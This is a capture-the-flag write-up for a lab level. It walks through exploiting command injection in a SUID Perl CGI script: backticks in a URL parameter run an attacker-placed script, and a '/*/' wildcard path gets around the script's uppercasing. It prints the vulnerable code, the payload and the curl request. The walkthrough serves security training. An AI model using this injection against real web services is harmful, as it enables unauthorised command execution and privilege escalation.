## 🧩 Solution

### 1️⃣ Inspect the home directory

List the files:

```bash id="l12a1"
ls -l
```

Output:

```id="l12a2"
-rwsr-sr-x+ 1 flag12 level12 464 Mar  5  2016 level12.pl
```

Observations:

* `level12.pl` is a **SUID Perl script**
* It is owned by `flag12`
* It runs with **`flag12` privileges**

This makes it a strong candidate for privilege escalation.


### 2️⃣ Analyze the script source code

View the script:

```perl id="l12a3"
#!/usr/bin/env perl
use CGI qw{param};
print "Content-type: text/html\n\n";

sub t {
    $nn = $_[1];
    $xx = $_[0];
    $xx =~ tr/a-z/A-Z/;        # convert to uppercase
    $xx =~ s/\s.*//;           # strip after first space
    @output = `egrep "^$xx" /tmp/xd 2>&1`;  # execute egrep
    foreach $line (@output) {
        ($f, $s) = split(/:/, $line);
        if($s =~ $nn) {
            return 1;
        }
    }
    return 0;
}

sub n {
    if($_[0] == 1) {
        print("..");
    } else {
        print(".");
    }
}

n(t(param("x"), param("y")));
```


### 🔎 Vulnerability Analysis

The critical line is:

```perl
@output = `egrep "^$xx" /tmp/xd 2>&1`;
```

Key points:

* `$xx` comes from `param("x")`
* It is inserted directly inside backticks
* Backticks execute a shell command
* No proper sanitization is performed

⚠️ This results in a **command injection vulnerability**.


### 3️⃣ Prepare a malicious payload

Create a script that executes `getflag`:

```bash id="l12a4"
echo 'getflag > /tmp/flag12' > /tmp/EXPLOIT
chmod +x /tmp/EXPLOIT
```


### 4️⃣ Trigger the exploit via HTTP request

Send a crafted request using `curl`:

```bash id="l12a5"
curl "http://localhost:4646/level12.pl?x=\`/*/EXPLOIT\`"
```

### 💡 Why this works

Perl executes:

```bash
`egrep "^`/*/EXPLOIT`" /tmp/xd`
```

The backticks inside the input are evaluated first:

* `/tmp/EXPLOIT` is executed
* It runs `getflag > /tmp/flag12`
* The output of that command is substituted into the `egrep` call

Even if `egrep` fails, the injected command has already executed.


### 5️⃣ Retrieve the flag

Check the file created by the exploit:

```bash id="l12a6"
cat /tmp/flag12
```

Output:

```id="l12a7"
Check flag. Here is your token : <flag_token>
```